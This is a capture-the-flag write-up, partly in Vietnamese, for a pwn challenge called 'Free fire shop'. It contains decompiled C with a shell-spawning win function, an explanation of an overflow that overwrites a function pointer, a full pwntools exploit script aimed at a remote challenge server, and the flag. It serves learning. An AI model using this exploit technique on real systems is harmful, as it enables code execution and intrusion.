# Free fire shop
## Source code
```c
int __fastcall __noreturn main(int argc, const char **argv, const char **envp)
{
  unsigned __int64 v3; // [rsp+8h] [rbp-8h]

  init(argc, argv, envp);
  while ( 1 )
  {
    v3 = (unsigned int)menu();
    if ( v3 == 7 )
    {
      puts("\n[+] Exiting!");
      exit(0);
    }
    if ( v3 > 7 )
    {
LABEL_19:
      puts("\n[-] Invalid command!");
    }
    else if ( v3 == 6 )
    {
      shoot();
    }
    else
    {
      if ( v3 > 6 )
        goto LABEL_19;
      switch ( v3 )
      {
        case 5uLL:
          choose_gun();
          break;
        case 4uLL:
          change_desc();
          break;
        case 3uLL:
          sell();
          break;
        case 1uLL:
          buy();
          break;
        case 2uLL:
          puts("\n [!] In maintenance");
          break;
        default:
          goto LABEL_19;
      }
    }
  }
}
__int64 menu()
{
  _BYTE buf[8]; // [rsp+10h] [rbp-10h] BYREF
  unsigned __int64 v2; // [rsp+18h] [rbp-8h]

  v2 = __readfsqword(0x28u);
  print_banner();
  print_status_bar();
  puts("1. Buy Weapon");
  puts("2. Upgrade Weapon");
  puts("3. Sell Weapon");
  puts("4. Edit Weapon Description");
  puts("5. Equip Weapon");
  puts("6. Fire Weapon");
  puts("7. Exit Armory");
  puts("--------------------------------------------------------");
  printf("> ");
  buf[(int)read(0, buf, 7u)] = 0;
  return __isoc23_strtoul(buf, 0, 0);
}
int print_banner()
{
  puts("\n=============================");
  puts("          FREE FIRE          ");
  return puts("=============================");
}
int print_status_bar()
{
  const char *v0; // rdx

  if ( active_gun )
    v0 = (const char *)active_gun;
  else
    v0 = "None";
  printf("Balance: %llu$ | Equipped: %s\n", balance, v0);
  return puts("--------------------------------------------------------");
}
__int64 buy()
{
  unsigned int v1; // [rsp+Ch] [rbp-14h] BYREF
  unsigned int v2; // [rsp+10h] [rbp-10h] BYREF
  int i; // [rsp+14h] [rbp-Ch]
  unsigned __int64 v4; // [rsp+18h] [rbp-8h]

  v4 = __readfsqword(0x28u);
  v1 = 0;
  v2 = 0;
  puts("\n Gun Shop:");
  printf(" %-4s | %-16s | %-5s | %-6s | %s\n", "ID", "Model", "ATK", "Price", "Description");
  puts("------+------------------+-------+--------+---------------------------------");
  for ( i = 0; i <= 4; ++i )
    printf(
      " [%d]  | %-16s | %-5u | %-5u$ | %s\n",
      i,
      &gun_shop[128 * (__int64)i],
      dword_40E0[32 * (__int64)i],
      dword_40E4[32 * (__int64)i],
      &gun_shop[128 * (__int64)i + 48]);
  puts("------------------------------------------------------");
  printf("[*] Current Balance: %llu$\n", balance);
  printf("ID > ");
  if ( (unsigned int)__isoc23_scanf("%u", &v1) == 1 && v1 <= 4 )
  {
    if ( balance >= (unsigned __int64)(unsigned int)dword_40E4[32 * (unsigned __int64)v1] )
    {
      printf("Slot [0-%d] > ", 9);
      if ( (unsigned int)__isoc23_scanf("%u", &v2) == 1 && v2 <= 9 )
      {
        balance -= (unsigned int)dword_40E4[32 * (unsigned __int64)v1];
        memcpy((char *)&inventory + 128 * (unsigned __int64)v2, &gun_shop[128 * (unsigned __int64)v1], 128u);
        printf("[+] Purchased! %s stored in [%u].\n", (const char *)&inventory + 128 * (unsigned __int64)v2, v2);
        return 0;
      }
      else
      {
        puts("[-] Invalid slot.");
        return 1;
      }
    }
    else
    {
      puts("[-] Insufficient funds.");
      return 1;
    }
  }
  else
  {
    puts("[-] invalid ID.");
    return 1;
  }
}
__int64 sell()
{
  unsigned int v1; // [rsp+0h] [rbp-10h] BYREF
  unsigned int v2; // [rsp+4h] [rbp-Ch]
  unsigned __int64 v3; // [rsp+8h] [rbp-8h]

  v3 = __readfsqword(0x28u);
  v1 = 0;
  printf("\nSlot [0-%d] > ", 9);
  if ( (unsigned int)__isoc23_scanf("%u", &v1) == 1 && v1 <= 9 && *((_BYTE *)&inventory + 128 * (unsigned __int64)v1) )
  {
    v2 = (int)((double)dword_4364[32 * (unsigned __int64)v1] * 0.5);
    balance += v2;
    if ( (_UNKNOWN *)active_gun == (_UNKNOWN *)((char *)&inventory + 128 * (unsigned __int64)v1) )
    {
      active_gun = 0;
      puts("[*] Weapon disabled.");
    }
    printf("[+] Sold %s for %u$.\n", (const char *)&inventory + 128 * (unsigned __int64)v1, v2);
    memset((char *)&inventory + 128 * (unsigned __int64)v1, 0, 0x80u);
    return 0;
  }
  else
  {
    puts("[-] Invalid slot.");
    return 1;
  }
}
__int64 change_desc()
{
  if ( active_gun )
  {
    printf("\n[+] Current Inscription: \"%s\"\n", (const char *)(active_gun + 48));
    printf("Enter new inscription > ");
    read(0, (void *)(active_gun + 48), 88u);
    return 0;
  }
  else
  {
    puts("\n[-] Please equip a weapon first.");
    return 1;
  }
}
__int64 choose_gun()
{
  unsigned int v1; // [rsp+4h] [rbp-1Ch] BYREF
  int v2; // [rsp+8h] [rbp-18h]
  int i; // [rsp+Ch] [rbp-14h]
  const char *v4; // [rsp+10h] [rbp-10h]
  unsigned __int64 v5; // [rsp+18h] [rbp-8h]

  v5 = __readfsqword(0x28u);
  v1 = 0;
  v2 = 0;
  puts("\nINVENTORY SLOTS:");
  printf(" %-5s | %-16s | %-5s | %-8s | %s\n", "Slot", "Weapon", "ATK", "Status", "Description");
  puts("-------+------------------+-------+----------+---------------------------------");
  for ( i = 0; i <= 9; ++i )
  {
    if ( *((_BYTE *)&inventory + 128 * (__int64)i) )
    {
      if ( (_UNKNOWN *)active_gun == (_UNKNOWN *)((char *)&inventory + 128 * (__int64)i) )
        v4 = "[ACTIVE]";
      else
        v4 = "Ready";
      printf(
        " [%02d]  | %-16s | %-5u | %-8s | %s\n",
        i,
        (const char *)&inventory + 128 * (__int64)i,
        *((_DWORD *)&unk_4360 + 32 * (__int64)i),
        v4,
        (const char *)&inventory + 128 * (__int64)i + 48);
      ++v2;
    }
  }
  puts("-------------------------------------------------------");
  if ( v2 )
  {
    printf("Equip slot > ");
    if ( (unsigned int)__isoc23_scanf("%u", &v1) == 1 && v1 <= 9 && *((_BYTE *)&inventory + 128 * (unsigned __int64)v1) )
    {
      active_gun = (__int64)&inventory + 128 * (unsigned __int64)v1;
      printf("[+] %s loaded.\n", (const char *)&inventory + 128 * (unsigned __int64)v1);
      return 0;
    }
    else
    {
      puts("[-] Invalid slot.");
      return 1;
    }
  }
  else
  {
    puts("[-] Empty inventory!");
    return 1;
  }
}
__int64 shoot()
{
  if ( active_gun )
  {
    (*(void (**)(void))(active_gun + 40))();    // pam pam func
    return 0;
  }
  else
  {
    puts("\n[-] Equip your weapon first!");
    return 1;
  }
}
int pam_pam()
{
  int result; // eax

  puts("\n Pam Pam!!");
  result = active_gun;
  if ( active_gun )
  {
    *(_DWORD *)(active_gun + 36) = (int)((double)*(int *)(active_gun + 36) * 0.9);
    return printf("[*] Weapon durability reduced. Current value: %u$\n", *(_DWORD *)(active_gun + 36));
  }
  return result;
}
int Meow_power()
{
  puts(asc_2180);
  return system("/bin/sh");
}
```
Code của bài này khá dài dòng nhưng lại đọc khá dễ hiểu chủ yếu dùng để che mắt và đe dọa tâm lý thí sinh 
## Bug
Buffer overflow của bài rất rõ ràng khi cho thay đổi description nhưng lại cho nhập lố 8 byte

<img width="1279" height="239" alt="image" src="https://github.com/user-attachments/assets/2380fee2-3682-41a8-8405-c65dfca07ed7" />

## How to solve
Cơ chế bảo mật của bài

<img width="827" height="238" alt="image" src="https://github.com/user-attachments/assets/85875d85-7cbf-4f05-af30-099524940388" />


Nếu không để ý thì chỉ thấy 8 byte lố kia chỉ đè lên `name` chứ chả ảnh hưởng gì lắm.Tuy nhiên nếu debug và tel binary ra thì sẽ thấy được hàm `active_gun` nằm ngay bên dưới `inventory`

<img width="884" height="121" alt="image" src="https://github.com/user-attachments/assets/8f50208e-47e6-4259-9bae-e76edec7a0f6" />


Có nghĩa là nếu ta chọn index 9 để lưu gun và change description thì 8 byte kia có thể đè lên được `active_gun`
- Vậy đè `active gun` thì làm được cái gì :
    - Đầu tiên `active gun` sẽ lưu ptr trỏ đến gun được equip. Đó chính là địa chỉ base và ta có thể leak nó, mà ta lại có hàm `win` nằm trên binary nốt 

        => Có được địa chỉ win và leak base
    - Thứ 2 là nếu ta check hàm kĩ thì sẽ thấy hàm shoot cho thực thi `active gun+40` và đó chính là hàm `pam pam`.

  <img width="963" height="135" alt="image" src="https://github.com/user-attachments/assets/76988c2e-fb71-433d-a77f-0cf135e4c79e" />


   <img width="1230" height="227" alt="image" src="https://github.com/user-attachments/assets/d766c4fe-f273-413a-b5cf-cc0cddac6481" />


    - Nhưng ta lại có thể thay đổi hàm `active gun`, nghĩa là chỉ cần ta nhập `win` vào description và set up `active gun` sao cho khi nó call thì không call hàm `pam pam` mà sẽ call `win` là done

Giờ đầu tiên là leak base thì ta chỉ cần nhập 80 byte vào `description` là vừa đủ không đè lên `active gun` mà vẫn đảm bảo có thể leak được, rồi chọn 1 option có in ra description là được

<img width="423" height="65" alt="image" src="https://github.com/user-attachments/assets/f766d4c8-9fce-43ca-8424-21ec882ecbed" />


Leak ra rồi thì giờ nhập win vào description và set up tăng active gun lên 8 byte rồi shoot là có thể call được hàm win

<img width="1349" height="406" alt="image" src="https://github.com/user-attachments/assets/bef38268-3469-4d8c-8ff0-f47d75e5362e" />


## Solution
```c
#!/usr/bin/python3
from pwn import *

context.binary = exe = ELF('./freefire', checksec=False)
libc = ELF('./libc.so.6', checksec=False) if args.LIBC else None
context.terminal = ["cmd.exe", "/c", "start", "wt.exe", "wsl.exe", "bash", "-c"]

def GDB():
    if not args.REMOTE:
        gdb.attach(p, gdbscript = '''

        c
        ''')

s  = lambda data               : p.send(data)
sl = lambda data               : p.sendline(data)
sa = lambda msg, data          : p.sendafter(msg, data)
sla= lambda msg, data          : p.sendlineafter(msg, data)
r  = lambda nbytes=4096        : p.recv(nbytes)
ru = lambda msg, drop=True     : p.recvuntil(msg, drop=drop)
rl = lambda                    : p.recvline()
ia = lambda                    : p.interactive()

if args.REMOTE:
    p = remote('62.171.183.36',30013)
else:
    p = process(exe.path)
# GDB()
###            Leak base         ###
sla(b'> ',b'1')
sla(b'ID > ',b'4')
sla(b'Slot [0-9] > ',b'9')
input()
sla(b'> ',b'5')
sla(b'Equip slot > ',b'9')
sla(b'> ',b'4')
sa(b'Enter new inscription > ',b'a'*80)
sla(b'> ',b'5')
ru(b'a'*80)
base_leak=u64(r(6)+b'\0'*2)
print('base leak:',hex(base_leak))
###           Get shell          ####
win=base_leak-0x33c2
print('win:',hex(win))
sla(b'Equip slot > ',b'-1')
sla(b'> ',b'4')
sa(b'Enter new inscription > ',p64(win)+b'a'*72+p64(base_leak+8))
sla(b'> ',b'6')
ia()
```
## Flag
KCSC{https://youtu.be/4591dCHe_sE?si=c3MFqNlTq58sVITK}
## Kinh nghiệm và bài học rút ra
- Bài luyện cho em khả năng đọc code khá nhiều khi code nhìn khá dài và phức tạp 
- Cùng với đó bài còn giúp em biết thêm về integer overflow 32 bit vì ở hàm choose gun em thấy index được khai báo ở dạng int nhưng khi nhập vào thì nhập dưới dạng unsigned nên em nghĩ nó sẽ có out of bound ở đây
- Qua quá trình tìm hiểu cũng như debug thì em thấy vì trong điều kiện thì index đã được ép kiểu hết thành unsigned nên nhập cho nó thành số âm thì nó sẽ vẫn lưu trữ được nhưng mà lấy ra so sánh thì nó lấy ra dưới dạng số unsigned nên không thể bypass được điều kiện

